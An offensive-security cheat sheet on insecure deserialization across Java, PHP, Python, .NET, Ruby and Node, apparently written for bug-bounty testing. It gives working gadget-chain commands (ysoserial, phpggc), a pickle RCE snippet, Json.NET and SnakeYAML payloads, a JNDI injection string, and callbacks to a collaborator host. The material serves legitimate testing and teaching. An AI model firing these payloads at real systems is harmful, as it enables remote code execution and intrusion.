# Insecure Deserialization

**What it is:** App turns attacker-controlled bytes back into an object. Untrusted data hits `unserialize`/`readObject`/`pickle.loads`/`BinaryFormatter` → gadget chains in loaded libraries reach RCE (or auth bypass, SSRF, file ops). One of the highest-impact classes — top-tier bounty when it lands.

## Where to look
- Cookies / hidden fields holding blobs: base64, `rO0AB` (Java), `TypeNameHandling` JSON, `__VIEWSTATE`.
- Import/export, "remember me" tokens, session data, message queues, caches (Redis/Memcached), API params that round-trip objects.
- File upload that gets processed (PHP `phar://`, ML model `.pkl`).

## Fingerprint the format
| Prefix / tell | Format |
|---|---|
| `rO0AB` (b64) / `AC ED 00 05` (hex) | **Java** serialized object |
| `{"$type":"...` / `TypeNameHandling` | **.NET Json.NET** |
| `__VIEWSTATE=` / `/wEP...` | **.NET ViewState** (LosFormatter) |
| `O:8:"stdClass"` / `a:2:{` | **PHP** serialize |
| `gASV` (b64) / `\x80\x04` | **Python pickle** |
| `BAh` (b64) `\x04\x08` | **Ruby Marshal** |
| `_$$ND_FUNC$$_` | **Node** node-serialize |

## Per-language exploitation

### Java (gadget chains)
No RCE by design — you need a **gadget chain** in a library on the classpath (Commons-Collections, Spring, Groovy, etc.). Generate with **ysoserial**:
```bash
java -jar ysoserial.jar CommonsCollections6 'curl http://COLLAB/j' | base64
```
- Detect blind via `URLDNS` (pure JDK, no lib needed) → DNS hit confirms deserialization even with no gadget:
```bash
java -jar ysoserial.jar URLDNS "http://COLLAB/" | base64
```
- JRMP / `ysoserial` exploit server for second-stage.

### PHP (POP chains + phar)
- `unserialize()` on user input → **POP chain** via magic methods (`__wakeup`, `__destruct`, `__toString`). Ready-made chains: **phpggc**:
```bash
phpggc Laravel/RCE9 system id | base64
phpggc Symfony/RCE4 system id
```
- **phar:// deserialization** — no `unserialize()` call needed. Any filesystem op (`file_exists`, `getimagesize`, `fopen`) on a `phar://` path deserializes the PHAR metadata:
```
upload evil.phar (as image), then trigger  file_exists("phar://uploads/evil.phar/x")
```

### Python (pickle — RCE by design)
`pickle.loads()` runs `__reduce__` → arbitrary code, no gadget needed:
```python
import pickle,os,base64
class E: 
    def __reduce__(self): return (os.system,("id",))
print(base64.b64encode(pickle.dumps(E())).decode())
```
Huge in **ML**: `.pkl`/`.pt` models on Hugging Face/MLflow execute on load. Also PyYAML `yaml.load` (unsafe), `jsonpickle`.

### .NET
- **ViewState**: if `__VIEWSTATE` is not MAC-protected (or the **machineKey/ValidationKey leaks** — e.g. SharePoint CVE-2025-53770/53771 chain, 85+ servers popped), forge with **ysoserial.net**:
```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c calc" --generator=<key> ...
```
- **Json.NET** `TypeNameHandling` = `All`/`Auto`/`Objects` → attacker sets `"$type"` to a dangerous type:
```json
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework",
 "MethodName":"Start","ObjectInstance":{"$type":"System.Diagnostics.Process, ...","StartInfo":{...}}}
```
- `BinaryFormatter`/`LosFormatter`/`NetDataContractSerializer` → ysoserial.net gadgets.

### Ruby / Node
- Ruby `Marshal.load` untrusted → gadget chains (universal RCE gadget for some versions).
- Node `node-serialize` `unserialize()` with `_$$ND_FUNC$$_` IIFE → RCE.

## 🎯 PoC — Request → Response (blind Java via URLDNS)
```http
GET /app HTTP/1.1
Host: target.com
Cookie: session=rO0ABXNyABFqYXZhLnV0aWwu...(URLDNS payload, b64)
```
```http
HTTP/1.1 200 OK
```
```
Collaborator DNS: <token>.COLLAB  from target egress  ← object deserialized = confirmed, then swap to a gadget chain
```

## Detection workflow
- [ ] Find any serialized blob (fingerprint table). Decode it.
- [ ] Send a **blind detector** first (Java `URLDNS`, PHP phar with Collaborator, pickle `os.system('curl COLLAB')`).
- [ ] If it bites, enumerate libs (error messages, JS, dependency files) → pick the matching gadget.
- [ ] Confirm with benign `id`/DNS. **No** shells/persistence on live targets.

## Tools
`ysoserial` (Java), `ysoserial.net`, `phpggc` (PHP), `GadgetProbe`/`Java Deserialization Scanner` (Burp), `marshalsec`, `viewgen` (.NET ViewState), Collaborator/interactsh.

## Impact
RCE (critical), plus SSRF/file-read/auth-bypass depending on gadget.

## Report notes
Prove with an OOB DNS/HTTP hit or benign command output. State the format + gadget. For ViewState, note whether the key leaked vs unsigned. Never run destructive payloads.

## Deep cuts — formats & filter bypasses beyond the basics
- [ ] **Jackson / FastJSON polymorphic (JSON RCE):** `enableDefaultTyping()` or `@JsonTypeInfo` → attacker sets `"@class"`/`@type` to a gadget (`com.sun.rowset.JdbcRowSetImpl` → JNDI/LDAP → RCE). FastJSON `{"@type":"..."}` (CVE-2022-25845 etc.). Test any Java JSON API with a type hint.
- [ ] **SnakeYAML (Java):** `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://collab/"]]]]` → RCE on `yaml.load` without safe constructor.
- [ ] **XMLDecoder (Java):** `<java><object class="java.lang.ProcessBuilder">...` — any endpoint doing `XMLDecoder.readObject` on user XML = RCE.
- [ ] **JNDI injection sinks:** a deserialized/logged/EL value reaching `InitialContext.lookup` → `ldap://collab/x` (log4shell-class). Test `${jndi:ldap://collab}` in headers/fields too.
- [ ] **JEP-290 / lookahead-filter bypass:** modern JVMs blocklist common gadgets — pivot to a **non-blocked** chain (`CommonsBeanutils`, `CommonsCollections7`, `Rome`, `Click`, `C3P0`, `MozillaRhino`), or JRMP.
- [ ] **PHP beyond POP:** `phar://` triggers on *any* fs op (`is_file`, `file_get_contents`, `getimagesize`, `unlink`, `md5_file`) — upload a JPEG/PHAR polyglot then trigger the fs call. Also `WhatWeb`/session-file poisoning.
- [ ] **.NET ViewState key sources:** hunt `web.config`/`machineKey` leaks (`.git`, backups, `04`/`08-infra/04`), Telerik `Telerik.Web.UI` dialog handler (CVE-2017-11317/9248), `LosFormatter`/`ObjectStateFormatter` in custom cookies; forge with `ysoserial.net` `-p ViewState`/`viewgen`.
- [ ] **Node:** `serialize-javascript`/`node-serialize` `_$$ND_FUNC$$_`, `funcster`, `cryo`; also prototype-pollution → gadget (`09-advanced/02`).
- [ ] **Python beyond pickle:** `PyYAML yaml.load` (unsafe), `jsonpickle`, `numpy.load(allow_pickle=True)`, `dill`, `joblib`, ML `.pkl/.pt/.h5` on model hubs, `pandas.read_pickle`.
- [ ] **Ruby:** `Marshal.load`, `Oj.load` (default mode), `YAML.load`/`Psych` (Rails cookie/`CVE-2013-0156`-class), universal gadget for the loaded Rails version.
- [ ] **Blind timing detection when OOB is blocked:** a gadget that sleeps, or size/latency difference on parse, confirms deserialization before you commit to a chain.

## Sources
PortSwigger Deserialization Academy; PayloadsAllTheThings; Google Cloud "Hunting Deserialization Exploits"; SharePoint CVE-2025-53770/53771 ViewState chain; ysoserial / ysoserial.net / phpggc gadget catalogs.
